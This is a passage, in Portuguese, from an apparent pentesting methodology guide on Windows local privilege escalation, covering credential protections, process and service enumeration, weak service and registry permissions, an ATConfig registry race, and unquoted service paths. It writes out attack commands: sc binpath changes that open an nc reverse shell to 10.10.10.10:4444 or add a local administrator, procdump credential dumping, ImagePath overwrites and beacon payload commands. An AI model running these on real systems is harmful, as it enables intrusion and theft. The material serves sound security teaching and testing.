msiexec /quiet /qn /i C:\Users\Steve.INFERNO\Downloads\alwe.msi
```

Para explorar esta vulnerabilidade, você pode usar: _exploit/windows/local/always_install_elevated_

## Antivírus e detectores

### Configurações de auditoria

Essas configurações determinam o que está sendo **registrado**, então você deve prestar atenção.

```
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System\Audit
```

### WEF

Windows Event Forwarding: é interessante saber para onde os logs são enviados.

```bash
reg query HKLM\Software\Policies\Microsoft\Windows\EventLog\EventForwarding\SubscriptionManager
```

### LAPS

**LAPS** foi projetado para **gerenciar as senhas de Administrador local**, garantindo que cada senha seja **única, aleatória e atualizada regularmente** em computadores ingressados em um domínio. Essas senhas são armazenadas com segurança no Active Directory e só podem ser acessadas por usuários que receberam permissões suficientes por meio de ACLs, permitindo que visualizem as senhas de administrador local se estiverem autorizados.


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

### WDigest

Se estiver ativo, **as senhas em texto simples são armazenadas no LSASS** (Local Security Authority Subsystem Service).\
[**Mais informações sobre WDigest nesta página**](../stealing-credentials/credentials-protections.md#wdigest).

```bash
reg query 'HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest' /v UseLogonCredential
```

### LSA Protection

A partir do **Windows 8.1**, a Microsoft introduziu uma proteção aprimorada para a Local Security Authority (LSA) para **bloquear** tentativas de processos não confiáveis de **ler sua memória** ou injetar código, protegendo ainda mais o sistema.\
[**Mais informações sobre LSA Protection aqui**](../stealing-credentials/credentials-protections.md#lsa-protection).

```bash
reg query 'HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\LSA' /v RunAsPPL
```

### Credential Guard

**Credential Guard** foi introduzido no **Windows 10**. Seu objetivo é proteger as credenciais armazenadas em um dispositivo contra ameaças como ataques pass-the-hash. [**Mais informações sobre o Credential Guard estão disponíveis aqui.**](../stealing-credentials/credentials-protections.md#credential-guard)

```bash
reg query 'HKLM\System\CurrentControlSet\Control\LSA' /v LsaCfgFlags
```

### Credenciais em cache

**Credenciais de domínio** são autenticadas pela **Autoridade de Segurança Local** (LSA) e utilizadas por componentes do sistema operacional. Quando os dados de logon de um usuário são autenticados por um pacote de segurança registrado, geralmente são estabelecidas credenciais de domínio para esse usuário.\
[**Mais informações sobre credenciais em cache aqui**](../stealing-credentials/credentials-protections.md#cached-credentials).

```bash
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\MICROSOFT\WINDOWS NT\CURRENTVERSION\WINLOGON" /v CACHEDLOGONSCOUNT
```

## Usuários e grupos

### Enumerar usuários e grupos

Você deve verificar se algum dos grupos aos quais pertence possui permissões interessantes.

```bash
# CMD
net users %username% #Me
net users #All local users
net localgroup #Groups
net localgroup Administrators #Who is inside Administrators group
whoami /all #Check the privileges

# PS
Get-WmiObject -Class Win32_UserAccount
Get-LocalUser | ft Name,Enabled,LastLogon
Get-ChildItem C:\Users -Force | select Name
Get-LocalGroupMember Administrators | ft Name, PrincipalSource
```

### Grupos privilegiados

Se você **pertencer a algum grupo privilegiado, poderá conseguir escalar privilégios**. Saiba mais sobre grupos privilegiados e como abusar deles para escalar privilégios aqui:


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### Manipulação de tokens

**Saiba mais** sobre o que é um **token** nesta página: [**Windows Tokens**](../authentication-credentials-uac-and-efs/index.html#access-tokens).\
Confira a página a seguir para **conhecer tokens interessantes** e saber como abusar deles:


{{#ref}}
privilege-escalation-abusing-tokens.md
{{#endref}}

### Usuários conectados / Sessões

```bash
qwinsta
klist sessions
```

### Pastas pessoais

```bash
dir C:\Users
Get-ChildItem C:\Users
```

### Política de Senhas

```bash
net accounts
```

### Obter o conteúdo da área de transferência

```bash
powershell -command "Get-Clipboard"
```

## Processos em execução

### Permissões de arquivos e pastas

Antes de tudo, ao listar os processos, **verifique se há senhas na linha de comando do processo**.\
Verifique se você pode **sobrescrever algum binário em execução** ou se tem permissões de gravação na pasta do binário para explorar possíveis [**DLL Hijacking attacks**](dll-hijacking/index.html):

```bash
Tasklist /SVC #List processes running and services
tasklist /v /fi "username eq system" #Filter "system" processes

#With allowed Usernames
Get-WmiObject -Query "Select * from Win32_Process" | where {$_.Name -notlike "svchost*"} | Select Name, Handle, @{Label="Owner";Expression={$_.GetOwner().User}} | ft -AutoSize

#Without usernames
Get-Process | where {$_.ProcessName -notlike "svchost*"} | ft ProcessName, Id
```

Sempre verifique se há [**electron/cef/chromium debuggers** em execução; você pode abusar deles para escalar privilégios](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md).

Um debugger listener pode ter vida curta, então sua ausência em uma única captura passiva de portas não prova que ele nunca esteve exposto. Correlacione qualquer listener observado com seu PID, o proprietário do processo e a capacidade do usuário com menos privilégios de acessá-lo; o nome de um aplicativo ou uma debug flag, por si só, não comprova execução de código entre usuários. Mantenha a enumeração de rotina passiva, sem enviar comandos ao debugger.

**Verificando as permissões dos binários dos processos**

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v "system32"^|find ":"') do (
	for /f eol^=^"^ delims^=^" %%z in ('echo %%x') do (
		icacls "%%z"
2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo.
	)
)
```

**Verificando as permissões das pastas dos binários dos processos (**[**DLL Hijacking**](dll-hijacking/index.html)**)

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v
"system32"^|find ":"') do for /f eol^=^"^ delims^=^" %%y in ('echo %%x') do (
	icacls "%%~dpy\" 2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users
todos %username%" && echo.
)
```

### Diretórios de pré-processadores dinâmicos do Snort

O Snort 2 pode carregar bibliotecas compartilhadas de um `dynamicpreprocessor directory` declarado na configuração selecionada com `snort.exe -c <config>`. Para uma tarefa agendada ou serviço que execute o Snort com outra conta, inspecione essa configuração específica e as ACLs do diretório de módulos declarado. Se seu token puder criar arquivos nesse local, o caminho é um candidato a revisão para execução de código quando a tarefa ou o serviço carregar módulos novamente. Verifique os privilégios efetivos da conta usada para executar o processo, a configuração ativa, a compatibilidade dos módulos e quaisquer restrições de negação ou compartilhamento; um diretório gravável, por si só, não comprova escalonamento. A [documentação dos pré-processadores dinâmicos do Snort](https://www.snort.org/documents/dpx-readme) descreve o carregamento de módulos em tempo de execução.

### Serviço Web privilegiado com uma raiz de documentos gravável

Em uma instalação do Apache no Windows, compare o caminho do executável do serviço e a conta usada para executá-lo com o `DocumentRoot` definido no `httpd.conf` ativo. Em um layout convencional do XAMPP, inspecione `C:\xampp\apache\conf\httpd.conf` e a ACL da raiz de documentos configurada, geralmente `C:\xampp\htdocs`. Se um usuário com menos privilégios puder criar arquivos nessa raiz enquanto o Apache estiver sendo executado como `LocalSystem`, a execução de código no servidor poderá atravessar o limite de privilégios do host. Confirme que o serviço está em execução, que o caminho exato está sendo servido e que um handler do lado do servidor processa o tipo de arquivo; uma raiz gravável, por si só, comprova apenas a criação de arquivos. Inspecione as ACLs sem gravar um arquivo de teste:

```powershell
Get-CimInstance Win32_Service -Filter "Name='Apache2.4'" | Select-Object Name, State, StartName, PathName
Select-String -Path 'C:\xampp\apache\conf\httpd.conf' -Pattern '^\s*DocumentRoot\s+'
icacls 'C:\xampp\htdocs'
```

Para uma instalação WAMP convencional, o serviço pode apontar para um `C:\wamp64\bin\apache\apache*\bin\httpd.exe` com versão específica (ou `C:\wamp\...` em um layout de 32 bits), com a configuração ao lado, em `conf\httpd.conf`, e uma raiz padrão em `C:\wamp64\www` ou `C:\wamp\www`. Verifique em conjunto o executável exato do serviço, a identidade usada para executá-lo, o `DocumentRoot` efetivo (incluindo a expansão de `${INSTALL_DIR}` e as substituições de virtual hosts) e a ACL da raiz. Um diretório WAMP gravável não comprova que o Apache é executado como `SYSTEM` ou que executa o arquivo enviado. [O Apache documenta como um serviço do Windows seleciona sua configuração](https://httpd.apache.org/docs/2.4/platform/windows.html#winnt-service).

### Raiz do IIS gravável e identidade de rede do pool de aplicativos

No IIS, mapeie um diretório físico gravável para um **site/aplicativo ativo** em `applicationHost.config` e, em seguida, identifique o pool configurado e o handler do lado do servidor. O código colocado em um diretório servido é executado como o pool somente se o IIS processar aquele tipo de arquivo e a rota estiver acessível. Verifique o acesso efetivo do usuário atual para criar arquivos, o estado de execução do site, o handler e as substituições por caminho antes de considerar um diretório gravável como execução de código.

A compilação dinâmica do ASP.NET apresenta outro caminho a ser analisado: arquivos gerados no diretório de compilação do aplicativo. O padrão é um diretório `Temporary ASP.NET Files` sob a instalação relevante do .NET Framework, mas o `<compilation tempDirectory>` do aplicativo pode alterá-lo. [A Microsoft documenta a localização e os subdiretórios por aplicativo](https://learn.microsoft.com/en-us/previous-versions/aspnet/ms366723%28v%3Dvs.100%29) e [recomenda isolar diretórios de compilação quando os pools de aplicativos não confiam uns nos outros](https://learn.microsoft.com/en-us/iis/manage/creating-websites/provisioning-iis-7-sites-for-shared-hosting#configuring-aspnet-temporary-compilation-directories). Se um token com menos privilégios puder alterar o código-fonte gerado no cache **específico** do aplicativo, determine se esse aplicativo o recompila sob uma [identidade de processo de trabalho](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities) mais privilegiada. Uma ACL de arquivo ou diretório, por si só, não comprova execução de código: correlacione o cache com o aplicativo ativo, o token e a ACL efetivos, as configurações de compilação, a identidade do processo e o momento de qualquer recompilação. Use uma análise de metadados somente leitura; não acione a compilação nem altere arquivos de cache durante a enumeração.

Um pool do IIS configurado como `ApplicationPoolIdentity` ou `NetworkService` geralmente autentica em recursos de domínio como a **conta do computador host**, embora seu token local possa ter poucos privilégios. `LocalSystem` já tem muitos privilégios localmente e também usa a conta do computador na rede; `LocalService` normalmente apresenta credenciais de rede anônimas. Um pool `SpecificUser` usa a conta configurada. [A Microsoft documenta esses tipos de identidade](https://learn.microsoft.com/en-us/iis/configuration/system.applicationhost/applicationpools/add/processmodel) e [a identidade de rede do pool de aplicativos](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities). Uma configuração de identidade omitida pode herdar os padrões do pool, que variam entre gerações do IIS; portanto, determine a configuração efetiva em vez de deduzi-la pelo nome do pool. Se a execução de código alcançar um pool com identidade de rede da conta do computador, avalie os direitos de diretório **daquele computador específico**. [DCSync](../active-directory-methodology/dcsync.md) exige direitos de replicação no contexto de nomenclatura do domínio; um ticket de conta de máquina ou a função do host, por si só, não comprova esses direitos. A enumeração passiva deve inspecionar configurações e ACLs sem enviar arquivos, realizar autenticação de rede ou solicitar tickets.

Para um handler ASP.NET legível que inicia um processo auxiliar, rastreie qualquer valor derivado da solicitação através da autenticação, descriptografia, validação e construção do comando. Um handler que concatena um token decodificado em `ProcessStartInfo("cmd", "/c ...")` pode permitir que metacaracteres do shell alterem o comando; [a Microsoft documenta os caracteres especiais do `cmd`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cmd). Determine se um chamador não confiável pode realmente influenciar o valor decodificado e acessar o handler; em seguida, identifique a identidade efetiva do pool de aplicativos ou a identidade representada e a identidade do processo filho. Uma linha de código-fonte legível, um listener localhost ou uma falha no formato do token, por si só, não comprova a execução de comandos privilegiados. Analise o código-fonte e a configuração do pool sem enviar solicitações forjadas nem executar o processo auxiliar durante a enumeração passiva.

Para um serviço PHP no Windows, um caminho controlado pela solicitação, passado para [`include` ou `require`](https://www.php.net/manual/en/function.include.php), pode avaliar um arquivo PHP gravável por um usuário de nível inferior com a identidade do worker. Confirme que a solicitação pode alcançar essa instrução, que o caminho resolvido aponta para um arquivo que o usuário de nível inferior pode modificar e o worker pode ler, que as restrições de caminho aplicáveis do PHP permitem o include e que o worker realmente é executado com privilégios mais altos. Um listener loopback ou um arquivo gravável, por si só, não comprova essa cadeia; inspecione o código-fonte, a identidade do serviço e as ACLs dos arquivos sem chamar o endpoint durante a enumeração passiva.

### Mineração de senhas na memória

Você pode criar um dump de memória de um processo em execução usando o **procdump** do Sysinternals. Serviços como FTP têm as **credenciais em texto não criptografado na memória**; tente fazer o dump da memória e ler as credenciais.

```bash
procdump.exe -accepteula -ma <proc_name_tasklist>
```

### Aplicativos GUI inseguros

**Aplicativos executados como SYSTEM podem permitir que um usuário abra um CMD ou navegue por diretórios.**

Exemplo: "Ajuda e Suporte do Windows" (Windows + F1), pesquise "prompt de comando" e clique em "Clique para abrir o Prompt de Comando"

### Importação de arquivos de projeto com privilégios

Um aplicativo que abre automaticamente projetos de um diretório de entrada gravável por um usuário de nível inferior cruza uma fronteira de confiança de entrada sob a conta do importador. Revise o **caminho gravável exato**, o processo ou a tarefa que o abre, sua identidade efetiva e a versão do parser. Um [problema histórico ao abrir/restaurar projetos do Ghidra](https://github.com/NationalSecurityAgency/ghidra/issues/71) permitia entidades externas XML nos metadados do projeto; uma entidade de rede no Windows poderia causar autenticação da conta que realiza a importação se as [políticas de saída SMB e NTLM](https://learn.microsoft.com/en-us/windows-server/storage/file-server/smb-ntlm-blocking) permitirem. Isso é uma pista de exposição de credenciais, não acesso imediato de administrador: a resposta precisa ser aproveitável por um caminho autorizado ou vulnerável separado, e as versões atuais devem ser avaliadas conforme o estado real dos patches. Não abra um projeto criado para esse fim durante a enumeração passiva; inspecione o fluxo de importação e as ACLs.

## Serviços

O direito [`SC_MANAGER_CREATE_SERVICE` do objeto Service Control Manager (SCM)](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights) é distinto dos direitos sobre um serviço existente. Uma [solicitação de acesso somente leitura bem-sucedida a `OpenSCManager`](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-openscmanagerw) para esse direito é uma pista para investigação, não uma prova de que um novo serviço pode ser executado. [`CreateService` retorna um identificador](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicew) com os direitos de acesso ao serviço solicitados durante sua criação; reabrir o serviço posteriormente realiza uma verificação de acesso separada e pode falhar mesmo quando o identificador original poderia ser usado. Verifique separadamente o token local ou remoto efetivo, os direitos concedidos ao identificador, a conta do serviço, a política de inicialização e o caminho do executável. Não crie nem inicie um serviço durante a enumeração passiva.

Para um caminho remoto de instalação de serviço, correlacione esses direitos do SCM com um compartilhamento no alvo no qual o **mesmo logon de rede** possa gravar, sua ACL NTFS subjacente e um caminho de executável local que a conta do serviço possa executar. Uma conta que não seja de administrador pode cruzar essa fronteira se houver direitos do SCM excepcionalmente amplos e também existir um caminho para colocar arquivos; um compartilhamento administrativo não é um pré-requisito inerente. O acesso de gravação ao compartilhamento por si só, ou uma pista isolada de criação de serviço no SCM, não demonstra que o novo serviço possa ser iniciado com uma identidade de nível superior.

Um serviço existente pode chamar um executável auxiliar na inicialização, no desligamento ou em outro evento do ciclo de vida, mesmo que esse auxiliar não esteja presente em seu `ImagePath`. Se o nome do auxiliar for resolvido para um diretório gravável por um usuário de nível inferior e o serviço for executado com uma identidade de nível superior, a ausência do arquivo auxiliar pode ser uma possibilidade condicional de substituição. Confirme o **código real do serviço ou a chamada documentada ao auxiliar**, o caminho do executável resolvido e a ordem de busca, os direitos para criar diretórios, a identidade do serviço e a existência de um gatilho de ciclo de vida disponível. Um diretório de serviço gravável ou um arquivo ausente, isoladamente, não demonstra que o serviço carregará o arquivo; a análise passiva não deve iniciar nem parar o serviço.

Para um serviço existente, [`SERVICE_START` permite fornecer argumentos a `StartService`](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-startservicew); esse direito é distinto de [`SERVICE_CHANGE_CONFIG`](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights). Revise o código do serviço ou a interface documentada antes de considerar o direito de iniciar como algo além de um direito de controle. Se o serviço usar um argumento escolhido pelo chamador como caminho de log ou exportação, verifique a identidade do serviço, o fluxo exato do argumento até a gravação, as restrições de caminho e as permissões do **arquivo criado**. Uma gravação em um diretório protegido só pode levar à escalada se houver um consumidor ou carregador privilegiado separado que aceite esse arquivo; um log gravável ou o direito de iniciar, isoladamente, não são suficientes. O inventário passivo não deve iniciar o serviço nem criar um arquivo de teste.

Para um agente de monitoramento NSClient++, um `nsclient.ini` legível é uma **pista para revisão da configuração**: ele pode conter credenciais da interface web, enquanto `boot.ini` pode redirecionar a configuração para outro local. Verifique a conta real do serviço, o listener WEB e a política de acesso, e se a função autenticada pode alterar configurações ou scripts. A execução privilegiada também exige `CheckExternalScripts` (ou outro caminho de execução habilitado), um direito efetivo para registrar ou modificar um comando e um gatilho que o execute sob a identidade do serviço. Um listener restrito a loopback ainda pode ser acessível a um usuário local, mas o caminho do arquivo, a senha ou o listener, isoladamente, não demonstram esses direitos. Revise metadados e permissões sem exibir segredos nem chamar a API web durante a enumeração passiva. Consulte o [layout de arquivos do NSClient++](https://nsclient.org/docs/concepts/file-layout/), as [orientações de segurança para web e scripts](https://nsclient.org/docs/setup/securing/) e a [configuração de scripts externos](https://nsclient.org/docs/reference/check/CheckExternalScripts/).

Para um serviço cujo `ImagePath` seja `nssm.exe`, inspecione a conta real usada para executar o serviço e o valor `HKLM\SYSTEM\CurrentControlSet\Services\<name>\Parameters\Application`: [o NSSM armazena ali o aplicativo filho](https://git.nssm.cc/nssm/nssm/src/96e7f4484a3dc962482c240909fd52b0e0226a60/registry.h), enquanto `AppDirectory` é o diretório de trabalho configurado. Verifique o executável filho e as ACLs de seu diretório pai antes de considerar as permissões do wrapper como toda a fronteira do serviço. Um endpoint WCF ou SOAP local exposto por esse processo filho é uma pista separada para investigação: confirme se o usuário com menos privilégios consegue acessar o listener, se a operação exata aceita a entrada desse usuário e se o processo filho do serviço executa a operação insegura com uma identidade de nível superior. A conta do serviço, uma URL de endpoint ou um caminho gravável, isoladamente, não comprovam a escalada; evite chamar operações do serviço durante a enumeração passiva.

Para uma operação WCF personalizada, rastreie uma string controlada pelo chamador até qualquer runspace do PowerShell. [`Pipeline.Commands.AddScript` adiciona texto de script](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.commandcollection.addscript), e [`Pipeline.Invoke` executa o pipeline](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.pipeline.invoke). Uma [`netTcpBinding` com credenciais de transporte do Windows](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/wcf/transport-of-nettcpbinding) autentica o cliente, mas a autorização para chamar essa **operação específica** e a identidade efetiva do runspace devem ser verificadas separadamente. Um caminho da entrada de um chamador com menos privilégios até `AddScript`, executado sob uma identidade de serviço de nível superior, é uma fronteira de execução de código; uma porta em escuta, um cliente autenticado ou um método não utilizado em um assembly não relacionado, isoladamente, não são provas. Revise estaticamente o serviço implantado, o contrato, a autorização e as configurações de impersonation sem chamar o endpoint durante a enumeração.

Service Triggers permitem que o Windows inicie um serviço quando certas condições ocorrem (atividade em named pipes/endpoints RPC, eventos ETW, disponibilidade de IP, chegada de dispositivos, atualização de GPO etc.). Mesmo sem direitos SERVICE_START, muitas vezes é possível iniciar serviços privilegiados acionando seus triggers. Veja aqui técnicas de enumeração e ativação:

-
{{#ref}}
service-triggers.md
{{#endref}}

### Serviço coletor de diagnóstico do Visual Studio

Instalações do Visual Studio com ferramentas de C/C++ podem incluir `VSStandardCollectorService150`, um serviço de diagnóstico configurado para ser executado como `LocalSystem`. [CVE-2024-20656](https://www.mdsec.co.uk/2024/01/cve-2024-20656-local-privilege-escalation-in-vsstandardcollectorservice150-service/) usou uma junction e uma race com object-manager-link para redirecionar uma redefinição de DACL do serviço. A escalada demonstrada também exigia um caminho de reparo MSI utilizável do Visual Studio Setup WMI Provider e o alvo `C:\ProgramData\Microsoft\VisualStudio\SetupWMI\MofCompiler.exe`. O componente foi corrigido em janeiro de 2024.

Na triagem passiva, inspecione a conta e o caminho do binário desse serviço, verifique se o caminho do compilador Setup WMI existe e confirme o estado dos patches do componente instalado. Uma entrada de serviço, a versão do produto Visual Studio ou o arquivo do compilador, isoladamente, não demonstram que o host esteja vulnerável. A inspeção não exige iniciar o serviço nem executar um reparo.

Obtenha uma lista de serviços:

```bash
net start
wmic service list brief
sc query
Get-Service
```

### Permissões

Você pode usar **sc** para obter informações sobre um serviço.

```bash
sc qc <service_name>
```

Recomenda-se ter o binário **accesschk** da _Sysinternals_ para verificar o nível de privilégio necessário para cada serviço.

```bash
accesschk.exe -ucqv <Service_Name> #Check rights for different groups
```

Recomenda-se verificar se "Authenticated Users" pode modificar algum serviço:

```bash
accesschk.exe -uwcqv "Authenticated Users" * /accepteula
accesschk.exe -uwcqv %USERNAME% * /accepteula
accesschk.exe -uwcqv "BUILTIN\Users" * /accepteula 2>nul
accesschk.exe -uwcqv "Todos" * /accepteula ::Spanish version
```

[Você pode baixar o accesschk.exe para XP aqui](https://github.com/ankh2054/windows-pentest/raw/master/Privelege/accesschk-2003-xp.exe)

### Habilitar serviço

Se você receber este erro (por exemplo, com SSDPSRV):

_Erro de sistema 1058._\
_O serviço não pode ser iniciado porque está desabilitado ou porque não há dispositivos habilitados associados a ele._

Você pode habilitá-lo usando

```bash
sc config SSDPSRV start= demand
sc config SSDPSRV obj= ".\LocalSystem" password= ""
```

**Leve em consideração que o serviço upnphost depende do SSDPSRV para funcionar (no XP SP1)**

**Outra solução alternativa** para esse problema é executar:

```
sc.exe config usosvc start= auto
```

### **Modificar o caminho do binário do serviço**

No cenário em que o grupo "Authenticated Users" possui **SERVICE_ALL_ACCESS** em um serviço, é possível modificar o binário executável do serviço. Para modificar e executar o **sc**:

```bash
sc config <Service_Name> binpath= "C:\nc.exe -nv 127.0.0.1 9988 -e C:\WINDOWS\System32\cmd.exe"
sc config <Service_Name> binpath= "net localgroup administrators username /add"
sc config <Service_Name> binpath= "cmd \c C:\Users\nc.exe 10.10.10.10 4444 -e cmd.exe"

sc config SSDPSRV binpath= "C:\Documents and Settings\PEPE\meter443.exe"
```

### Reiniciar serviço

```bash
wmic service NAMEOFSERVICE call startservice
net stop [service name] && net start [service name]
```

Privilégios podem ser escalados por meio de várias permissões:

- **SERVICE_CHANGE_CONFIG**: Permite reconfigurar o binário do serviço.
- **WRITE_DAC**: Permite reconfigurar permissões, possibilitando alterar as configurações do serviço.
- **WRITE_OWNER**: Permite adquirir a propriedade e reconfigurar permissões.
- **GENERIC_WRITE**: Herda a capacidade de alterar as configurações do serviço.
- **GENERIC_ALL**: Também herda a capacidade de alterar as configurações do serviço.

Para detectar e explorar essa vulnerabilidade, é possível utilizar _exploit/windows/local/service_permissions_.

### Permissões fracas nos binários dos serviços

Se um serviço é executado como **`LocalSystem`**, **`LocalService`**, **`NetworkService`** ou uma conta de domínio privilegiada, mas **usuários com poucos privilégios podem modificar o EXE do serviço ou a pasta pai**, muitas vezes é possível sequestrar o serviço **substituindo o binário e reiniciando o serviço**.

**Verifique se você consegue modificar o binário executado por um serviço** ou se tem **permissões de gravação na pasta** onde o binário está localizado ([**DLL Hijacking**](dll-hijacking/index.html))**.**\
Você pode obter todos os binários executados por serviços usando **wmic** (não no system32) e verificar suas permissões usando **icacls**:

```bash
for /f "tokens=2 delims='='" %a in ('wmic service list full^|find /i "pathname"^|find /i /v "system32"') do @echo %a >> %temp%\perm.txt

for /f eol^=^"^ delims^=^" %a in (%temp%\perm.txt) do cmd.exe /c icacls "%a" 2>nul | findstr "(M) (F) :\"
```

Você também pode usar **sc** e **icacls**:

```bash
sc qc <service_name>
icacls "C:\path\to\service.exe"

sc query state= all | findstr "SERVICE_NAME:" >> C:\Temp\Servicenames.txt
FOR /F "tokens=2 delims= " %i in (C:\Temp\Servicenames.txt) DO @echo %i >> C:\Temp\services.txt
FOR /F %i in (C:\Temp\services.txt) DO @sc qc %i | findstr "BINARY_PATH_NAME" >> C:\Temp\path.txt
```

Procure ACLs perigosas concedidas a **`Everyone`**, **`BUILTIN\Users`** ou **`Authenticated Users`**, especialmente **`(F)`**, **`(M)`** ou **`(W)`** no executável do serviço ou no diretório que o contém. Um fluxo prático de exploração é:<sup>[[27]](#references)</sup>

1. Confirme a conta do serviço e o caminho do executável com `sc qc <service_name>`.
2. Confirme se o binário pode ser gravado com `icacls <path>`.
3. Substitua o binário do serviço por um payload ou por um binário de serviço malicioso válido.
4. Reinicie o serviço com `sc stop <service_name> && sc start <service_name>` (ou aguarde uma reinicialização / um acionador do serviço).

Verificações automatizadas úteis:<sup>[[28]](#references)</sup>

```powershell
. .\PowerUp.ps1
Get-ModifiableServiceFile -Verbose

SharpUp.exe audit ModifiableServiceBinaries
. .\PrivescCheck.ps1
Invoke-PrivescCheck -Extended -Audit
```

> Se o serviço não permitir que um usuário comum o reinicie, verifique se ele inicia automaticamente na inicialização, se tem uma ação de falha que o reinicia ou se pode ser acionado indiretamente pelo aplicativo que o utiliza.

### Permissões para modificar o registro do serviço

Você deve verificar se consegue modificar algum registro de serviço.\
Você pode **verificar** suas **permissões** sobre o **registro** de um serviço fazendo:

```bash
reg query hklm\System\CurrentControlSet\Services /s /v imagepath #Get the binary paths of the services

#Try to write every service with its current content (to check if you have write permissions)
for /f %a in ('reg query hklm\system\currentcontrolset\services') do del %temp%\reg.hiv 2>nul & reg save %a %temp%\reg.hiv 2>nul && reg restore %a %temp%\reg.hiv 2>nul && echo You can modify %a

get-acl HKLM:\System\CurrentControlSet\services\* | Format-List * | findstr /i "<Username> Users Path Everyone"
```

O teste de permissões original foi descrito assim:

Deve-se verificar se **Authenticated Users** ou **NT AUTHORITY\INTERACTIVE** possuem permissões `FullControl`. Em caso afirmativo, o binário executado pelo serviço pode ser alterado.

Verifique se **Authenticated Users** ou **NT AUTHORITY\INTERACTIVE** têm permissões de registro que permitem gravação em uma determinada chave do serviço. Uma entrada de ACL, por si só, não comprova acesso efetivo: entradas de negação, o token atual e as permissões herdadas também são relevantes. Os direitos sobre a chave do Registro são distintos dos direitos `SERVICE_CHANGE_CONFIG` e `SERVICE_START` do objeto do serviço. A escalada também exige um campo utilizável na configuração do serviço, uma forma de acioná-lo e uma identidade de serviço com mais privilégios. Consulte os [direitos de chave do Registro](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-key-security-and-access-rights) e a [referência de direitos de acesso a serviços](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights) da Microsoft.

Para alterar o Path do binário executado:

```bash
reg add HKLM\SYSTEM\CurrentControlSet\services\<service_name> /v ImagePath /t REG_EXPAND_SZ /d C:\path\new\binary /f
```

### Corrida de link simbólico no Registry para gravar um valor arbitrário em HKLM (ATConfig)

Alguns recursos de acessibilidade do Windows criam chaves **ATConfig** por usuário, que depois são copiadas por um processo **SYSTEM** para uma chave de sessão em HKLM. Uma **corrida de link simbólico** no Registry pode redirecionar essa gravação privilegiada para **qualquer caminho em HKLM**, oferecendo uma primitiva de **gravação de valor** arbitrário em HKLM.<sup>[[18]](#references)</sup>

Locais das chaves (exemplo: Teclado Virtual `osk`):

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATs` lista os recursos de acessibilidade instalados.
- `HKCU\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATConfig\<feature>` armazena a configuração controlada pelo usuário.
- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\Session<session id>\ATConfig\<feature>` é criada durante o logon/transições para a área de trabalho segura e pode ser gravada pelo usuário.

Fluxo de abuso (CVE-2026-24291 / ATConfig):

1. Preencha o valor de **HKCU ATConfig** que você quer que seja gravado pelo SYSTEM.
2. Acione a cópia para a área de trabalho segura (por exemplo, **LockWorkstation**), que inicia o fluxo do broker AT.
3. **Vença a corrida** colocando um **oplock** em `C:\Program Files\Common Files\microsoft shared\ink\fsdefinitions\oskmenu.xml`; quando o oplock for acionado, substitua a chave **HKLM Session ATConfig** por um **link de Registry** para um destino protegido em HKLM.
4. O SYSTEM grava o valor escolhido pelo atacante no caminho HKLM redirecionado.

Depois de obter a gravação de valor arbitrário em HKLM, faça pivot para LPE sobrescrevendo valores de configuração de serviços:

- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\ImagePath` (EXE/linha de comando)
- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\Parameters\ServiceDll` (DLL)

Escolha um serviço que um usuário comum possa iniciar (por exemplo, **`msiserver`**) e acione-o após a gravação. **Nota:** a implementação pública do exploit **bloqueia a estação de trabalho** como parte da corrida.

Ferramentas de exemplo (RegPwn BOF / standalone):<sup>[[19]](#references)</sup>

```bash
beacon> regpwn C:\payload.exe SYSTEM\CurrentControlSet\Services\msiserver ImagePath
beacon> regpwn C:\evil.dll SYSTEM\CurrentControlSet\Services\SomeService\Parameters ServiceDll
net start msiserver
```

### Permissões AppendData/AddSubdirectory no registro de serviços

Se você tiver essa permissão sobre um registro, isso significa que **pode criar sub-registros a partir dele**. No caso dos serviços do Windows, isso é **suficiente para executar código arbitrário:**


{{#ref}}
appenddata-addsubdirectory-permission-over-service-registry.md
{{#endref}}

### Unquoted Service Paths

Se o caminho para um executável não estiver entre aspas, o Windows tentará executar cada trecho que termine antes de um espaço.

Por exemplo, para o caminho _C:\Program Files\Some Folder\Service.exe_, o Windows tentará executar:

```bash
C:\Program.exe
C:\Program Files\Some.exe
C:\Program Files\Some Folder\Service.exe
```

Liste todos os caminhos de serviço sem aspas, excluindo os que pertencem aos serviços internos do Windows:

```bash
wmic service get name,pathname,displayname,startmode | findstr /i auto | findstr /i /v "C:\Windows" | findstr /i /v '\"'
wmic service get name,displayname,pathname,startmode | findstr /i /v "C:\Windows\system32" | findstr /i /v '\"'  # Not only auto services

# Using PowerUp.ps1
Get-ServiceUnquoted -Verbose
```

```bash
for /f "tokens=2" %%n in ('sc query state^= all^| findstr SERVICE_NAME') do (
